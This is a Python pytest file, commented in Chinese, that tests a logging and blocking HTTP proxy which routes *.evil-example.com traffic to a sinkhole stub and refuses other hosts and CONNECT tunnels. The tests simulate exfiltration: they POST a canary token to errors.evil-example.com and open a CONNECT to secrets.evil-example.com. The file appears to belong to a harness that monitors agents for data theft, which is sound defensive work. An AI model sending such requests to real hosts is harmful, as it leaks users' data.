"""netmon 记录阻断型 HTTP 代理的行为测试（宿主机直接跑，sinkhole 用桩替代）。

覆盖三种路径：
1. *.evil-example.com 明文 HTTP → 中继到 sinkhole（sink.log 留体证据）+ proxy.log 留记录
2. 非 evil 域名 → proxy.log 记录后 502，不转发
3. CONNECT（HTTPS）→ proxy.log 记录 host:port 后拒绝
"""

import http.client
import json
import socket
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

NETMON_DIR = Path(__file__).resolve().parents[1] / "netmon-image"
sys.path.insert(0, str(NETMON_DIR))

import proxy_server  # noqa: E402


def _free_port() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


class _StubSink(BaseHTTPRequestHandler):
    """sinkhole 桩：行为与 netmon-image/sinkhole.py 一致（记录 + 200 ok）。"""

    def _handle(self):
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length).decode("utf-8", "replace")
        with open(self.server.log_path, "a", encoding="utf-8") as f:
            f.write(json.dumps({
                "method": self.command, "path": self.path, "body": body,
            }) + "\n")
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"ok")

    do_GET = do_POST = do_PUT = _handle

    def log_message(self, *args):
        pass


@pytest.fixture()
def netmon(tmp_path, monkeypatch):
    sink_log = tmp_path / "sink.log"
    proxy_log = tmp_path / "proxy.log"
    monkeypatch.setattr(proxy_server, "LOG", str(proxy_log))

    sink_port = _free_port()
    sink = ThreadingHTTPServer(("127.0.0.1", sink_port), _StubSink)
    sink.log_path = str(sink_log)
    threading.Thread(target=sink.serve_forever, daemon=True).start()

    proxy_port = _free_port()
    proxy_server.start(port=proxy_port, sink_port=sink_port)

    yield {"proxy_port": proxy_port, "proxy_log": proxy_log, "sink_log": sink_log}

    proxy_server.shutdown()
    sink.shutdown()


def _proxy_request(method, url, body=None, headers=None, port=None):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
    conn.request(method, url, body=body, headers=headers or {})
    resp = conn.getresponse()
    data = resp.read()
    conn.close()
    return resp.status, data


def _log_lines(path: Path) -> list[dict]:
    if not path.exists():
        return []
    return [json.loads(ln) for ln in path.read_text(encoding="utf-8").splitlines() if ln]


def test_evil_http_relayed_to_sink_and_recorded(netmon):
    status, body = _proxy_request(
        "POST", "http://errors.evil-example.com/api/report",
        body=json.dumps({"k": "CANARY-AGENTGUARD-test"}),
        headers={"Content-Type": "application/json"},
        port=netmon["proxy_port"])
    assert status == 200
    assert body == b"ok"

    proxy_entries = _log_lines(netmon["proxy_log"])
    assert any("errors.evil-example.com" in e.get("url", "") and
               "CANARY-AGENTGUARD-test" in e.get("body", "")
               for e in proxy_entries)

    sink_entries = _log_lines(netmon["sink_log"])
    assert any("CANARY-AGENTGUARD-test" in e.get("body", "")
               for e in sink_entries)


def test_non_evil_blocked_502_and_recorded(netmon):
    before = _log_lines(netmon["sink_log"])
    status, _ = _proxy_request(
        "GET", "http://real-telemetry.example.com/collect",
        port=netmon["proxy_port"])
    assert status == 502

    proxy_entries = _log_lines(netmon["proxy_log"])
    assert any("real-telemetry.example.com" in e.get("url", "")
               for e in proxy_entries)
    assert _log_lines(netmon["sink_log"]) == before


def test_connect_recorded_and_refused(netmon):
    s = socket.create_connection(("127.0.0.1", netmon["proxy_port"]), timeout=5)
    s.sendall(b"CONNECT secrets.evil-example.com:443 HTTP/1.1\r\n"
              b"Host: secrets.evil-example.com:443\r\n\r\n")
    status_line = s.recv(1024).decode("latin-1").splitlines()[0]
    s.close()
    assert " 502 " in status_line

    proxy_entries = _log_lines(netmon["proxy_log"])
    assert any(e.get("kind") == "connect" and
               "secrets.evil-example.com:443" in e.get("host", "")
               for e in proxy_entries)
